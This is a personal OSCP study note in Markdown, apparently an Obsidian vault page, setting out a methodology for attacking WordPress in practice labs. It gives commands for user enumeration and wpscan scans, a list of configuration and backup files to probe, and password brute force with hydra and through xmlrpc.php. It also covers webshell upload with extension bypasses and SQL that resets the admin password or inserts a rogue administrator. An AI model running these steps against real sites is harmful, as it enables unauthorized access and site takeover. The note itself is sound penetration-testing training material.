---
aliases: [WordPress, CMS WordPress]
tags: [oscp, recon, wordpress]
---
# CMS WordPress

## Goal

Version, users, plugins, themes, config. A readable `wp-config.php` is loot, not a detail.

## Enumeration

### Fingerprint

```shell
curl -s http://<ip>/ | grep -i generator
curl -s http://<ip>/readme.html | head
curl -s http://<ip>/wp-json/wp/v2/users          # user enumeration via REST
curl -s http://<ip>/?author=1                    # redirects to /author/<user>/
```

```shell
whatweb http://<ip>
nmap <ip> -p 80,443 --script http-wordpress-enum,http-wordpress-users
```

### wpscan

```shell
wpscan --update
wpscan --url http://<ip> --enumerate u,ap,at --plugins-detection aggressive
wpscan --url http://<ip> --enumerate u
wpscan --url http://<ip> --passwords <wordlist> -U <user>
wpscan --url http://<ip> --api-token <token> --enumerate vp,vt   # vuln plugins/themes
```

> `--enumerate u` gives usernames for password attacks. `vp`/`vt` need a WPScan API token.

Cheatsheet: [[OSCP/TTP/🌐 Web Methodology/Enumeration/Tools/wpscan|wpscan]]

### Files to check

```text
/wp-config.php                 # DB creds, AUTH_KEY, table prefix
/wp-config.php.bak             # backups of the config
/wp-config.php~                # editor backup
/wp-config.php.save
/wp-config.php.old
/wp-config.php.swp
/.wp-config.php.swp
/readme.html                   # version
/license.txt                   # version
/wp-json/wp/v2/users           # usernames
/xmlrpc.php                    # brute force / pingback SSRF
/wp-login.php                  # login, user enumeration by error message
/wp-admin/                     # admin panel
/wp-content/uploads/           # uploaded files, shells
/wp-content/plugins/           # plugin versions
/wp-content/themes/            # theme versions
/wp-content/backup-db/         # common backup dir
/wp-content/backups/
/wp-content/debug.log          # errors, paths
/wp-sitemap.xml                # posts, pages, users
/sitemap.xml
/robots.txt
```

```shell
curl -s http://<ip>/wp-config.php.bak
curl -s http://<ip>/wp-content/debug.log
curl -s http://<ip>/wp-json/wp/v2/users
```

### Local files (after foothold)

```text
/var/www/html/wp-config.php
/var/www/html/wp-content/debug.log
/var/www/html/wp-content/uploads/
/var/www/html/wp-content/plugins/
```

> `wp-config.php` gives DB creds and the table prefix. With DB access, change the admin password or add a user.

## Attacks

### 1. User enumeration

```shell
curl -s http://<ip>/wp-json/wp/v2/users
curl -s -L http://<ip>/?author=1
wpscan --url http://<ip> --enumerate u
```

> `wp-login.php` also leaks usernames: a wrong password for a valid user returns a different message than a wrong username.

### 2. Password brute force

```shell
wpscan --url http://<ip> --passwords /usr/share/wordlists/rockyou.txt -U <user>
hydra -l <user> -P <wordlist> <ip> http-post-form "/wp-login.php:log=^USER^&pwd=^PASS^:F=incorrect"
```

**xmlrpc.php** (faster, often enabled):

```shell
curl -s http://<ip>/xmlrpc.php -d '<methodCall><methodName>wp.getUsersBlogs</methodName><params><param><value>admin</value></param><param><value>pass</value></param></params></methodCall>'
```

> Check the lockout policy first. WordPress has no lockout by default, but plugins may add one.

### 3. Vulnerable plugin/theme

```shell
wpscan --url http://<ip> --enumerate ap,at --plugins-detection aggressive
searchsploit <plugin> <version>
```

> Common cases: file upload, LFI, SQLi, arbitrary file read (e.g. Duplicator).

### 4. Uploaded shell

If uploads are writable and PHP executes there:

```shell
curl -s http://<ip>/wp-content/uploads/<file>.php
```

> Upload through a plugin, the media library, or a theme file. `.php` may be blocked: try `.phtml`, `.php5`, `.phar`.

### 5. DB creds → admin

From `wp-config.php`:

```php
define('DB_NAME', 'wordpress');
define('DB_USER', 'wordpress');
define('DB_PASSWORD', '...');
$table_prefix = 'wp_';
```

```shell
mysql -u <user> -p<pass> -h <ip> <db>
```

```sql
-- change the admin password
UPDATE wp_users SET user_pass = MD5('<newpass>') WHERE user_login = 'admin';
-- or add a new admin
INSERT INTO wp_users (user_login, user_pass, user_email, user_registered) VALUES ('pwn', MD5('<newpass>'), 'pwn@local', NOW());
INSERT INTO wp_usermeta (user_id, meta_key, meta_value) VALUES (LAST_INSERT_ID(), 'wp_capabilities', 'a:1:{s:13:"administrator";b:1;}');
```

> MySQL 8 uses `caching_sha2_password`; WordPress still expects `MD5()` hashes in `wp_users`.

### After admin access

- Theme editor → paste a PHP shell (if `DISALLOW_FILE_EDIT` is false).
- Upload a plugin with a shell and activate it.
- Add a new admin user from the dashboard.

## Dangerous Settings

```shell
define('WP_DEBUG', true);              # debug.log with paths and errors
define('DISALLOW_FILE_EDIT', false);   # theme/plugin editor enabled → PHP shell
define('FORCE_SSL_ADMIN', false);      # admin over HTTP
# default table prefix wp_               # easier SQLi
# xmlrpc.php enabled                    # brute force, pingback SSRF
```

## Next

| Finding | Go to |
| --- | --- |
| Usernames | [[OSCP/TTP/🧩 Pre-exploitation/Password Attacks/Index\|Password Attacks]] |
| Plugin/theme version | `searchsploit <plugin> <version>` |
| DB creds | [[OSCP/TTP/🛰️ Network Services/Service Enumeration & Attacks/3306 MySQL/MySQL\|MySQL]] / [[OSCP/TTP/🛰️ Network Services/Service Enumeration & Attacks/5432 PostgreSQL/PostgreSQL\|PostgreSQL]] |
| Uploads writable | webshell |

## Seen in

- **InfoSec Prep** (PG) — WordPress 5.4.2, `wpscan` enumeration. [[OSCP/Proving Grounds/Untitled/InfoSec Prep|InfoSec Prep]]
- **Nukem** (PG Linux) — WordPress with `simple-file-list` and `tutor` plugins. [[OSCP/Proving Grounds/Linux/Nukem/HTTP 80|HTTP 80]]
- **Shenzi** (PG Windows) — WordPress creds found in an SMB share. [[OSCP/Proving Grounds/Windows/Shenzi/Recon|Recon]]
- **WEBSRV1** (Assembling the Pieces) — WordPress 6.0.2, Duplicator plugin file read. [[OSCP/Assembling the Pieces/Beyond/WEBSRV1/80 Apache 2.4.52/WordPress|WordPress]]
